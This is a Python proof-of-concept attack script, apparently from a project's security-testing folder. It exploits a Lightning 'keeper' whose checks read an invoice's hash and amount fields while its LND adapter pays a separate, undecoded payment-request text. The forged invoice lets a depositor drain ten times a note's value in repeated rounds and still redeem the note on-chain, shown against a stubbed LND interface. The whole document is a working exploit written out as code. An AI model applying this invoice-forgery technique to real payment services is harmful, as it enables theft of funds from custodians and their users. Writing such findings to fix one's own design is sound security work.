"""lnd_invoice_fields.py: the keeper's software checks an invoice's fields; the LND adapter pays its text.

NOT RUN ON LND. No Lightning node can run here. This runs the repository's own driver.py and
lnd_node.py, unchanged, against a stand-in for LND's REST replies, built the way
`ln_tests.py --plumbing` builds its own. What the stand-in does with POST /v2/router/send is
what LND's router.proto says: it pays the payment request it was handed, for the hash and the
amount that request carries.

The attack. Rules D2 and D3 are checked on `inv.payment_hash` and `inv.amount`, fields of an object
the user hands over. The signature (D6) covers the same fields. lnd_node.LndNode.pay then sends
`inv.payment_request`, a second copy of the invoice in the same object, which nobody on the
keeper's side decoded. A user sets the fields to what the note names and the text to an invoice of
its own, for any amount. The keeper's node pays the text. The books look for a payment with the
note's release hash, the node knows none, rule D4 says "failed", and the note is owed again.

    cd DIR/attacks && python3 lnd_invoice_fields.py
"""
import base64
import os
import sys

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "proto"))

from btc import Key, p2wsh, sha256, single_key_script  # noqa: E402
from chain import Chain  # noqa: E402
from driver import Coins, Driver, invoice_details, request_message  # noqa: E402
from keeper import LIVE, Keeper  # noqa: E402
from lnd_node import LndInvoice, LndNode  # noqa: E402
from receipts import PAID, build_demand  # noqa: E402
from watcher import Watcher  # noqa: E402

KEEPER_PUB = "02" + "11" * 32
MALLORY_PUB = "03" + "22" * 32


class FakeLnd:
    """LND's REST interface for the keeper's node, as far as lnd_node.py uses it.

    `requests` is what every payment request really says: text -> (payee, hash, sats, preimage or None).
    """

    def __init__(self):
        self.requests, self.invoices, self.payments, self.sent_bodies = {}, [], [], []

    def call(self, method, path, body=None, params=None, timeout=60):
        if (method, path) == ("GET", "/v1/getinfo"):
            return {"identity_pubkey": KEEPER_PUB, "chains": [{"chain": "bitcoin", "network": "regtest"}]}
        if (method, path) == ("POST", "/v1/invoices"):  # the keeper's own invoice, for a deposit
            secret = base64.b64decode(body["r_preimage"])
            text = "lnbcrt-keeper-" + sha256(secret).hex()[:16]
            self.requests[text] = (KEEPER_PUB, sha256(secret), int(body["value"]), secret)
            self.invoices.append({"r_hash": base64.b64encode(sha256(secret)).decode(), "state": "OPEN"})
            return {"payment_request": text}
        if method == "GET" and path.startswith("/v1/payreq/"):
            payee, h, sats, _ = self.requests[path[len("/v1/payreq/"):]]
            return {"destination": payee, "payment_hash": h.hex(), "num_satoshis": str(sats), "cltv_expiry": "40"}
        if (method, path) == ("GET", "/v1/invoices"):
            return {"invoices": self.invoices}
        if (method, path) == ("GET", "/v1/payments"):
            return {"payments": self.payments}
        raise AssertionError(f"nothing planned for {method} {path}")

    def first(self, method, path, body=None, timeout=60):
        assert (method, path) == ("POST", "/v2/router/send")
        self.sent_bodies.append(body)
        payee, h, sats, preimage = self.requests[body["payment_request"]]  # LND pays what the request says
        if any(p["payment_hash"] == h.hex() and p["status"] == "SUCCEEDED" for p in self.payments):
            raise AssertionError("LND does not pay an invoice it has paid")
        if "amt" in body:
            raise AssertionError("LND refuses amt for a request that states its amount")
        p = {"payment_hash": h.hex(), "status": "SUCCEEDED", "payment_preimage": preimage.hex(), "value_sat": str(sats),
             "htlcs": [{"route": {"total_time_lock": 143}}]}
        self.payments.append(p)
        return p

    def pay_keeper_invoice(self, text):
        """Somebody outside pays an invoice of the keeper's: LND settles it."""
        _, h, sats, _ = self.requests[text]
        for i in self.invoices:
            if base64.b64decode(i["r_hash"]) == h:
                i.update(state="SETTLED", amt_paid_sat=str(sats))


def main():
    lnd = FakeLnd()
    node = LndNode.__new__(LndNode)
    node.name, node.rest, node.pubkey, node.learned = "keeper", lnd, KEEPER_PUB, {}

    chain = Chain()
    keeper_key = Key("atk-lnd-keeper")
    K = Keeper(keeper_key, 144, 1500)
    ks = single_key_script(keeper_key.pub)
    coins = Coins(keeper_key, [chain.faucet(p2wsh(ks), 1_000_000) for _ in range(3)])
    chain.mine(144)
    D = Driver(K, node, chain, coins)

    # Mallory deposits 50,000 sats, honestly.
    mallory, s = Key("atk-lnd-mallory"), sha256(b"mallory's release secret")
    n, sig, inv = D.deposit(mallory.pub, 50_000, sha256(s), "mallory")
    lnd.pay_keeper_invoice(inv.payment_request)
    D.step()
    assert K.recs[n.hash()].state == LIVE
    print(f"Mallory holds a live note of {n.amount} sats")

    took = 0
    for round_ in range(3):
        # An invoice of Mallory's own node, for ten times the note, on a hash that is not the note's.
        # A new one each round: LND does not pay one invoice twice.
        own_secret = sha256(b"mallory's own invoice %d" % round_)
        text = f"lnbcrt-mallory-500k-{round_}"
        lnd.requests[text] = (MALLORY_PUB, sha256(own_secret), 500_000, own_secret)
        # The fields say what rules D2, D3 and D5 want to read. The text is the invoice above.
        forged = LndInvoice(payee=MALLORY_PUB, payment_hash=n.release, amount=n.amount, final_wait=40,
                            payment_request=text)
        request = mallory.sign_msg(request_message("withdraw", n.hash(), invoice_details(forged)))
        D.withdraw(n.hash(), forged, request)  # not refused
        body = lnd.sent_bodies[-1]
        paid = lnd.payments[-1]
        took += int(paid["value_sat"])
        print(f"round {round_ + 1}: the driver checked hash {forged.payment_hash.hex()[:12]}.. and {forged.amount} sats; "
              f"the node was told to pay {body['payment_request']!r}")
        print(f"         LND paid {paid['value_sat']} sats on hash {paid['payment_hash'][:12]}..; "
              f"note is {K.recs[n.hash()].state!r}, books audit {K.audit()}")
        assert K.recs[n.hash()].state == LIVE and bytes.fromhex(paid["payment_hash"]) != n.release

    # And the note is still owed: a demand on it is paid on the chain as well.
    purse = Key("atk-lnd-purse")
    ps = single_key_script(purse.pub)
    k = D.activation_secret(n.hash())
    demand = build_demand(n, k, chain.faucet(p2wsh(ps), 100_000), purse, ps, p2wsh(ps))
    assert chain.submit(demand).ok
    D.step()
    [row] = [r for r in Watcher(chain, {demand.txid: (n, sig)}).scan() if r["demand_txid"] == demand.txid]
    on_chain = sum(v for _t, _v, v, _h in chain.outputs_to(n.pay_spk()))
    assert row["outcome"] == PAID and on_chain == n.amount
    print(f"the keeper took in {n.amount} sats; it paid {took} over Lightning and {on_chain} on the chain "
          f"(demand verdict: {row['outcome']})")
    print("FINDING HOLDS against the stand-in for LND's REST replies. Not run on LND.")
    chain.engine.p.stdin.close()


if __name__ == "__main__":
    main()
